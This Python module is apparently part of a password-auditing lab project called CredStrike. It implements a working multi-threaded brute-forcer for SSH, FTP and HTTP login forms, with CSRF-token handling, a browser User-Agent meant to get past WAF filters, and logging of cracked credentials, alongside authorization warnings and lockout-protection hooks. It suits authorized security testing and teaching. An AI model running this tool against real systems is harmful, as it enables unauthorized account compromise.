"""
CredStrike - Multi-Threaded Authentication Brute-Forcer
Synthetic Password Auditing Lab

Phase 2 (Member 2): Authentication Testing Module

Features:
- SSH credential testing (paramiko)
- FTP credential testing (ftplib)
- HTTP login-form credential testing (requests)
- Thread-pool based concurrent testing
- Global rate control + lockout protection via the Phase 3 CredSafety engine
  (delay timers, request pacing, consecutive-failure cooldowns, halt on
  lockout indicators)

Only test systems and accounts you are explicitly authorized to test.
Use synthetic/lab targets. This module's built-in `delay` is only a per-worker
courtesy pause; all real pacing and lockout protection lives in
Modules/CredSafety.py, which is plugged in through SafetyHook.
"""

from dataclasses import dataclass, field, replace
from html import unescape
from pathlib import Path
from queue import Empty, Queue
from threading import Thread, Lock, Event, local
from time import sleep, time
from urllib.parse import urljoin
import ftplib
import logging
import re
import socket

import requests

try:
    import paramiko
except ImportError:
    paramiko = None

try:  # launched through main.py (package import)
    from Modules import CredSafety
    from Modules import CredHistory
except ImportError:  # launched directly as Modules/CredAttack.py
    import CredSafety
    import CredHistory


# A normal browser User-Agent: some login forms / WAFs reject the default
# "python-requests/x.y" agent outright.
DEFAULT_HTTP_USER_AGENT = (
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
)

# Socket/handshake failures (refused, reset, "Error reading SSH protocol
# banner", EOF before the banner) mean the target is unreachable or its SSH
# daemon dropped us. They are NOT wrong-password responses, so they must not
# feed the lockout/cooldown logic. After this many in a row the audit stops:
# hammering a host that is down only produces noise and wasted attempts.
MAX_CONSECUTIVE_CONNECTION_ERRORS = 5


def extract_csrf_token(html, field_name):
    """
    Pull a hidden-input token out of a login page.

    Handles both attribute orders (name before value and value before name),
    any quote style, and HTML-escaped values. Returns "" when absent.
    """

    if not html or not field_name:
        return ""

    name = re.escape(field_name)

    patterns = (
        rf"""<input\b[^>]*\sname\s*=\s*["']{name}["'][^>]*\svalue\s*=\s*["']([^"']*)["']""",
        rf"""<input\b[^>]*\svalue\s*=\s*["']([^"']*)["'][^>]*\sname\s*=\s*["']{name}["']""",
    )

    for pattern in patterns:
        match = re.search(pattern, html, re.IGNORECASE)

        if match:
            return unescape(match.group(1))

    return ""


def resolve_input_path(raw_path):
    """
    Return the candidate locations for a user-supplied path, in priority order.

    Relative paths are tried against the current working directory first, then
    against this file's directory, so a wordlist kept next to this script is
    found no matter where the script is launched from. Surrounding quotes are
    stripped to tolerate copy-pasted paths.
    """

    cleaned = raw_path.strip().strip('"').strip("'")
    candidate = Path(cleaned).expanduser()

    if candidate.is_absolute():
        return [candidate]

    return [Path.cwd() / candidate, Path(__file__).resolve().parent / candidate]


@dataclass
class AttackConfig:
    service: str            # "ssh" | "ftp" | "http"
    target: str
    port: int
    usernames: list
    wordlist_path: str
    threads: int = 4
    delay: float = 0.0
    timeout: float = 5.0

    # SSH: retries for transport/handshake errors before an attempt is
    # reported as a connectivity failure.
    connect_retries: int = 2
    connect_retry_delay: float = 1.0

    # HTTP login-form specific
    http_url: str = ""
    http_user_field: str = "username"
    http_pass_field: str = "password"
    http_fail_text: str = "invalid"
    http_success_text: str = ""      # positive success marker (more reliable)
    http_csrf_field: str = ""        # hidden token field, enables GET + token
    http_csrf_url: str = ""          # page holding the token (default: http_url)
    http_user_agent: str = DEFAULT_HTTP_USER_AGENT


class SafetyHook:
    """
    Default no-op hook. Phase 3 (CredSafety) supplies a SafetyEngine with real
    lockout-threshold / backoff logic without BruteForcer needing to know
    about it. Signatures stay optional-arg so a minimal hook still works.
    """

    def before_attempt(self, username=None):
        pass

    def after_attempt(self, success, username=None, detail=None):
        pass

    def should_stop(self):
        return False

    def should_skip(self, username=None):
        return False


@dataclass
class AttemptResult:
    """Outcome of a single authentication attempt."""

    success: bool
    detail: str = ""    # target's own failure text, scanned for lockout signs
    connection_error: bool = False  # transport/handshake failure, not a login


class BruteForcer:

    def __init__(self, config, safety=None, audit=None, session_id=None):

        self.config = config
        self.safety = safety or SafetyHook()

        # Phase 4: optional AuditLog + session id. Logging failures must never
        # interrupt the audit, so every call goes through _audit_call().
        self.audit = audit
        self.session_id = session_id

        self.found = []
        self.attempts = 0
        self.account_stats = {}
        self.halt_reason = ""
        self._connection_error_streak = 0

        # HTTP state must be per-worker: requests.Session is not thread-safe,
        # and cookies/keep-alive connections must not leak between workers.
        self._http_local = local()

        self.lock = Lock()
        self.stop_event = Event()

    def _audit_call(self, action, *args, **kwargs):

        if self.audit is None:
            return None

        try:
            return getattr(self.audit, action)(*args, **kwargs)
        except Exception as error:
            print(f"[-] Audit logging failed ({action}): {error}")
            return None

    def _count_attempt(self, username=None, success=False):

        with self.lock:

            self.attempts += 1

            if username is not None:
                stats = self.account_stats.setdefault(
                    username, {"attempts": 0, "failures": 0, "successes": 0}
                )
                stats["attempts"] += 1
                stats["successes" if success else "failures"] += 1

    def _record_success(self, username, password):

        with self.lock:
            if (username, password) in self.found:
                return
            self.found.append((username, password))

        print(f"[+] VALID CREDENTIALS FOUND -> {username}:{password}")

        self._audit_call(
            "record_credential",
            self.session_id,
            username,
            password,
            self.config.service,
            self.config.target,
            self.config.port,
        )

    def _ssh_connect(self, username, password):
        """Open one authenticated SSH connection, or raise the original error."""

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        try:
            client.connect(
                self.config.target,
                port=self.config.port,
                username=username,
                password=password,
                timeout=self.config.timeout,
                banner_timeout=self.config.timeout,
                auth_timeout=self.config.timeout,
                look_for_keys=False,
                allow_agent=False,
            )
        except BaseException:
            client.close()
            raise

        return client

    def test_ssh(self, username, password):

        if paramiko is None:
            raise RuntimeError(
                "paramiko is not installed. Run: pip install paramiko"
            )

        retries = max(int(self.config.connect_retries), 0)
        last_error = None

        for attempt_number in range(retries + 1):

            try:
                client = self._ssh_connect(username, password)
                client.close()
                return AttemptResult(True, "authenticated")

            except paramiko.AuthenticationException as error:
                return AttemptResult(False, str(error) or "authentication failed")

            except (socket.timeout, socket.error, EOFError, paramiko.SSHException) as error:
                # "Error reading SSH protocol banner" / EOF / refused: the
                # socket died before the password was ever checked.
                last_error = error

                if attempt_number < retries:
                    pause = max(float(self.config.connect_retry_delay), 0.0)
                    if pause:
                        sleep(pause)
                    continue

        print(f"[-] Connection issue for {username}: {last_error}")
        return AttemptResult(
            False,
            f"{type(last_error).__name__}: {last_error}",
            connection_error=True,
        )

    def test_ftp(self, username, password):

        ftp = ftplib.FTP(timeout=self.config.timeout)

        try:
            ftp.connect(self.config.target, self.config.port)
            ftp.login(username, password)
            return AttemptResult(True, "authenticated")

        except ftplib.error_perm as error:
            return AttemptResult(False, str(error))

        except ftplib.Error as error:
            # e.g. 421 "too many connections" - a classic throttling response.
            return AttemptResult(False, str(error))

        except (socket.timeout, socket.error, OSError) as error:
            print(f"[-] Connection issue for {username}: {error}")
            return AttemptResult(False, f"{type(error).__name__}: {error}")

        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

    def _http_session(self):
        """A requests.Session owned by this worker thread."""

        session = getattr(self._http_local, "session", None)

        if session is None:

            session = requests.Session()

            session.headers.update(
                {
                    "User-Agent": self.config.http_user_agent,
                    "Accept": (
                        "text/html,application/xhtml+xml,application/xml;"
                        "q=0.9,*/*;q=0.8"
                    ),
                    "Accept-Language": "en-US,en;q=0.9",
                }
            )

            self._http_local.session = session

        return session

    def _fetch_csrf_token(self, session):
        """GET the login page and extract the configured hidden token."""

        page_url = urljoin(
            self.config.http_url,
            self.config.http_csrf_url or self.config.http_url,
        )

        response = session.get(
            page_url, timeout=self.config.timeout, allow_redirects=True
        )

        return extract_csrf_token(response.text or "", self.config.http_csrf_field)

    def test_http(self, username, password):

        payload = {
            self.config.http_user_field: username,
            self.config.http_pass_field: password,
        }

        try:
            session = self._http_session()

            # Fresh server session per attempt: otherwise a successful login
            # (or a stale cookie) makes every later password look valid.
            session.cookies.clear()

            if self.config.http_csrf_field:
                token = self._fetch_csrf_token(session)

                if not token:
                    return AttemptResult(
                        False, f"CSRF token field '{self.config.http_csrf_field}' not found"
                    )

                payload[self.config.http_csrf_field] = token

            response = session.post(
                self.config.http_url,
                data=payload,
                timeout=self.config.timeout,
                allow_redirects=True,
            )

            body = response.text or ""
            status = response.status_code
            reason = (response.reason or "").strip()
            detail = f"HTTP {status} {reason}: {body[:200]}".rstrip()

            # Throttling, WAF blocks and auth challenges are never a login.
            if status in (401, 403, 429):
                return AttemptResult(False, detail)

            # Anything outside 2xx/3xx (500, 502, ...) is not a valid session.
            if not 200 <= status < 400:
                return AttemptResult(False, detail)

            body_lower = body.lower()

            if self.config.http_success_text:
                if self.config.http_success_text.lower() in body_lower:
                    return AttemptResult(True, "authenticated")
                return AttemptResult(False, detail)

            if self.config.http_fail_text.lower() in body_lower:
                return AttemptResult(False, detail)

            return AttemptResult(True, "authenticated")

        except requests.RequestException as error:
            print(f"[-] Connection issue for {username}: {error}")
            return AttemptResult(False, f"{type(error).__name__}: {error}")

    def _execute(self, username, password):

        service = self.config.service

        if service == "ssh":
            return self.test_ssh(username, password)
        if service == "ftp":
            return self.test_ftp(username, password)
        if service == "http":
            return self.test_http(username, password)

        raise ValueError(f"Unsupported service: {service}")

    def attempt(self, username, password):

        if self.stop_event.is_set() or self.safety.should_stop():
            self.stop_event.set()
            return

        if self.safety.should_skip(username):
            return

        try:
            self.safety.before_attempt(username)
        except CredSafety.AuditHalted:
            self.stop_event.set()
            return

        # Pacing may have taken a while (cooldown); the account could have been
        # locked or abandoned by another thread in the meantime.
        if self.safety.should_skip(username):
            return

        result = self._execute(username, password)

        self._count_attempt(username, result.success)

        if result.connection_error:
            # Keep transport failures out of the lockout/cooldown engine: a
            # dropped socket is not evidence that the password was wrong.
            with self.lock:
                self._connection_error_streak += 1
                streak = self._connection_error_streak
                halt = (
                    streak >= MAX_CONSECUTIVE_CONNECTION_ERRORS
                    and not self.stop_event.is_set()
                )

                if halt:
                    self.halt_reason = (
                        f"target unreachable - {streak} consecutive connection "
                        "error(s), last: " + result.detail
                    )
                    self.stop_event.set()

            if halt:
                print(f"\n[x] {self.halt_reason}")
                print("[x] Check that the host is up and sshd is listening.\n")

            return

        with self.lock:
            self._connection_error_streak = 0

        self.safety.after_attempt(result.success, username, result.detail)

        if self.safety.should_stop():
            self.stop_event.set()

        if result.success:
            self._record_success(username, password)

        if self.config.delay:
            sleep(self.config.delay)

    def _validate_http_config(self):

        url = self.config.http_url.strip()

        if not url.lower().startswith(("http://", "https://")):
            raise ValueError(
                "HTTP audit requires a login form URL starting with "
                "http:// or https://"
            )

        page_url = urljoin(url, self.config.http_csrf_url.strip() or url)

        if not page_url.lower().startswith(("http://", "https://")):
            raise ValueError(
                "The CSRF token page must be an absolute http:// or https:// URL"
            )

    def _preflight_http(self):
        """
        Fetch the login page once before queueing work, so a misconfigured
        CSRF field name fails fast instead of wasting thousands of attempts.
        """

        if not self.config.http_csrf_field:
            return

        session = requests.Session()
        session.headers.update({"User-Agent": self.config.http_user_agent})

        try:
            token = self._fetch_csrf_token(session)
        except requests.RequestException as error:
            raise RuntimeError(f"Could not fetch the login page: {error}")
        finally:
            session.close()

        if not token:
            raise ValueError(
                f"CSRF field '{self.config.http_csrf_field}' was not found on "
                f"{self.config.http_csrf_url or self.config.http_url}"
            )

        print("[*] CSRF token field found on the login page")

    def _drain(self, job_queue):
        """Mark queued jobs done so run() can finish after a halt."""

        while True:
            try:
                job_queue.get_nowait()
            except Empty:
                return
            else:
                job_queue.task_done()

    def _worker(self, job_queue):

        while True:

            try:
                username, password = job_queue.get_nowait()
            except Empty:
                return

            if self.stop_event.is_set() or self.safety.should_stop():
                self.stop_event.set()
                job_queue.task_done()
                self._drain(job_queue)
                return

            try:
                self.attempt(username, password)
            except Exception as error:
                # One bad attempt must not kill the pool: that would leave
                # queued jobs un-drained and hang job_queue.join().
                print(f"[-] Attempt failed for {username}: {error}")
            finally:
                job_queue.task_done()

    def load_passwords(self):

        for wordlist in resolve_input_path(self.config.wordlist_path):
            if wordlist.exists():
                break
        else:
            tried = "\n".join(
                f"  - {path}" for path in resolve_input_path(self.config.wordlist_path)
            )
            raise FileNotFoundError(
                f"Wordlist not found: {self.config.wordlist_path}\nTried:\n{tried}"
            )

        return [
            line.strip()
            for line in wordlist.read_text(encoding="utf-8", errors="ignore").splitlines()
            if line.strip()
        ]

    def run(self):

        if self.config.service not in ("ssh", "ftp", "http"):
            raise ValueError(f"Unsupported service: {self.config.service}")

        if self.config.service == "ssh" and paramiko is None:
            raise RuntimeError(
                "paramiko is not installed. Run: pip install paramiko"
            )

        if self.config.service == "ssh":
            # Paramiko logs a full traceback ("Exception (client): Error reading
            # SSH protocol banner") from its transport thread for every failed
            # handshake. We report those failures ourselves, so keep the noise
            # out of the console.
            logging.getLogger("paramiko.transport").setLevel(logging.CRITICAL)

        if self.config.service == "http":
            self._validate_http_config()
            self._preflight_http()

        passwords = self.load_passwords()

        job_queue = Queue()

        for username in self.config.usernames:
            for password in passwords:
                job_queue.put((username, password))

        total_jobs = job_queue.qsize()

        print(f"\n[*] Target: {self.config.target}:{self.config.port} ({self.config.service})")
        print(f"[*] Loaded {len(passwords)} password(s) for {len(self.config.usernames)} username(s)")
        print(f"[*] Total attempts queued: {total_jobs}")
        print(f"[*] Launching {self.config.threads} worker thread(s)...")

        settings = getattr(self.safety, "config", None)
        if settings is not None:
            print(
                f"[*] Rate control: {settings.min_delay:.2f}s minimum delay, "
                f"{settings.cooldown:.1f}s cooldown after "
                f"{settings.failure_threshold} consecutive failure(s)"
            )
            print(
                "[*] Lockout protection: "
                + (
                    "halt on first lockout signal"
                    if settings.halt_on_lockout
                    else f"halt after {settings.lockout_threshold} account(s) show lockout signs"
                )
            )
        print()

        start_time = time()

        workers = [
            Thread(target=self._worker, args=(job_queue,), daemon=True)
            for _ in range(self.config.threads)
        ]

        for worker in workers:
            worker.start()

        job_queue.join()

        for worker in workers:
            worker.join(timeout=1)

        elapsed = time() - start_time

        print("\n" + "=" * 45)
        print("           AUDIT SUMMARY")
        print("=" * 45)
        print(f"{'Attempts made':20}: {self.attempts}")
        print(f"{'Valid pairs found':20}: {len(self.found)}")
        print(f"{'Elapsed time':20}: {elapsed:.2f}s")

        safety_report = getattr(self.safety, "summary_lines", None)
        if safety_report is not None:
            for line in safety_report():
                print(line)

        if self.audit is not None:
            db_path = getattr(self.audit, "db_path", "")
            print(f"{'Audit log':20}: session {self.session_id} -> {db_path}")

        print("=" * 45)

        halted = self.stop_event.is_set() or self.safety.should_stop()
        reason = getattr(self.safety, "halt_reason", "") if halted else ""
        if halted and not reason:
            reason = self.halt_reason

        if halted:
            print(f"[!] Audit stopped early: {reason or 'stopped'}")
            print("[!] Remaining attempts were skipped to protect the target.\n")

        self._finish_audit(halted, reason, elapsed)

        return self.found

    def _finish_audit(self, halted, reason, elapsed):
        """Phase 4: write final session metrics, per-account stats and events."""

        if self.audit is None or self.session_id is None:
            return

        failures = sum(stats["failures"] for stats in self.account_stats.values())
        successes = sum(stats["successes"] for stats in self.account_stats.values())

        locked = set(getattr(self.safety, "locked_accounts", []) or [])

        account_rows = [
            {
                "username": username,
                "attempts": stats["attempts"],
                "failures": stats["failures"],
                "successes": stats["successes"],
                "locked": username in locked,
                "abandoned": self.safety.should_skip(username),
            }
            for username, stats in sorted(self.account_stats.items())
        ]

        self._audit_call(
            "finish_session",
            self.session_id,
            status="halted" if halted else "completed",
            attempts=self.attempts,
            failures=failures,
            successes=successes,
            found=len(self.found),
            elapsed=elapsed,
            halt_reason=reason,
            account_stats=account_rows,
            events=list(getattr(self.safety, "events", []) or []),
        )


def get_positive_integer(message, default=None):

    while True:

        raw = input(message).strip()

        if not raw and default is not None:
            return default

        try:
            value = int(raw)
            if value > 0:
                return value
            print("[-] Enter a number greater than zero.")

        except ValueError:
            print("[-] Invalid input. Please enter an integer.")


def get_non_negative_float(message, default=0.0):

    while True:

        raw = input(f"{message} (default {default}): ").strip()

        if not raw:
            return default

        try:
            value = float(raw)
        except ValueError:
            print("[-] Invalid input. Please enter a number.")
            continue

        if value < 0:
            print("[-] Delay cannot be negative.")
            continue

        return value


def get_service_choice():

    print("\n[1] SSH")
    print("[2] FTP")
    print("[3] HTTP login form")

    mapping = {"1": "ssh", "2": "ftp", "3": "http"}

    while True:
        choice = input("[?] Select target service: ").strip()
        if choice in mapping:
            return mapping[choice]
        print("[-] Invalid choice.")


def get_usernames():

    raw = input(
        "[?] Username(s), comma-separated (or path to a username file): "
    ).strip()

    for path in resolve_input_path(raw):
        if path.exists():
            return [
                line.strip()
                for line in path.read_text(encoding="utf-8").splitlines()
                if line.strip()
            ]

    return [username.strip() for username in raw.split(",") if username.strip()]


def main():

    print("\n" + "=" * 45)
    print("     CREDSTRIKE AUTHENTICATION AUDIT")
    print("=" * 45)
    print("\nOnly use this against systems you are explicitly")
    print("authorized to test (lab / synthetic targets).\n")

    service = get_service_choice()

    target = input("[?] Target host/IP: ").strip()

    default_ports = {"ssh": 22, "ftp": 21, "http": 80}
    port = get_positive_integer(
        f"[?] Port (default {default_ports[service]}): ",
        default=default_ports[service],
    )

    usernames = get_usernames()

    wordlist_path = input("[?] Path to wordlist (.txt): ").strip()

    threads = get_positive_integer("[?] Number of threads (default 4): ", default=4)

    # Phase 3 safety engine: start from the defaults saved via main.py menu 2,
    # and let this run override the global pacing delay.
    safety_config = replace(CredSafety.DEFAULT_CONFIG)
    safety_config.min_delay = get_non_negative_float(
        "[?] Minimum delay between attempts in seconds (global pacing)",
        default=safety_config.min_delay,
    )

    print("\n[*] Phase 3 safety settings:")
    for line in CredSafety.describe_config(safety_config):
        print(f"    - {line}")
    print("    (change these via main.py -> 'Configure Audit Settings')\n")

    config_kwargs = dict(
        service=service,
        target=target,
        port=port,
        usernames=usernames,
        wordlist_path=wordlist_path,
        threads=threads,
        delay=0.0,  # pacing is handled globally by the safety engine
    )

    if service == "http":
        config_kwargs["http_url"] = input("[?] Login form URL: ").strip()
        config_kwargs["http_user_field"] = input(
            "[?] Username field name (default 'username'): "
        ).strip() or "username"
        config_kwargs["http_pass_field"] = input(
            "[?] Password field name (default 'password'): "
        ).strip() or "password"
        config_kwargs["http_fail_text"] = input(
            "[?] Text present only on failed login (default 'invalid'): "
        ).strip() or "invalid"
        config_kwargs["http_success_text"] = input(
            "[?] Text present only on successful login (blank = detect by "
            "absence of the failure text): "
        ).strip()
        config_kwargs["http_csrf_field"] = input(
            "[?] CSRF/hidden token field name (blank if the form has none): "
        ).strip()

        if config_kwargs["http_csrf_field"]:
            config_kwargs["http_csrf_url"] = input(
                "[?] Page containing the token (blank = login form URL): "
            ).strip()

    config = AttackConfig(**config_kwargs)

    safety_engine = CredSafety.SafetyEngine(safety_config)

    # Phase 4: open the audit log and register this run. If the database cannot
    # be opened, keep auditing with logging disabled rather than aborting.
    audit = None
    session_id = None

    try:
        audit = CredHistory.AuditLog()
        session_id = audit.start_session(config, safety_config)
        print(f"[*] Audit log: session {session_id} -> {audit.db_path.resolve()}")
    except Exception as error:
        print(f"[-] Audit logging disabled: {error}")
        if audit is not None:
            try:
                audit.close()
            except Exception:
                pass
        audit = None
        session_id = None

    forcer = BruteForcer(
        config,
        safety=safety_engine,
        audit=audit,
        session_id=session_id,
    )

    try:
        forcer.run()
    except Exception as error:
        if audit is not None and session_id is not None:
            try:
                audit.abort_session(session_id, str(error))
            except Exception:
                pass
        raise
    finally:
        if audit is not None:
            audit.close()

    print("\n[+] CredAttack finished.")


if __name__ == "__main__":
    main()
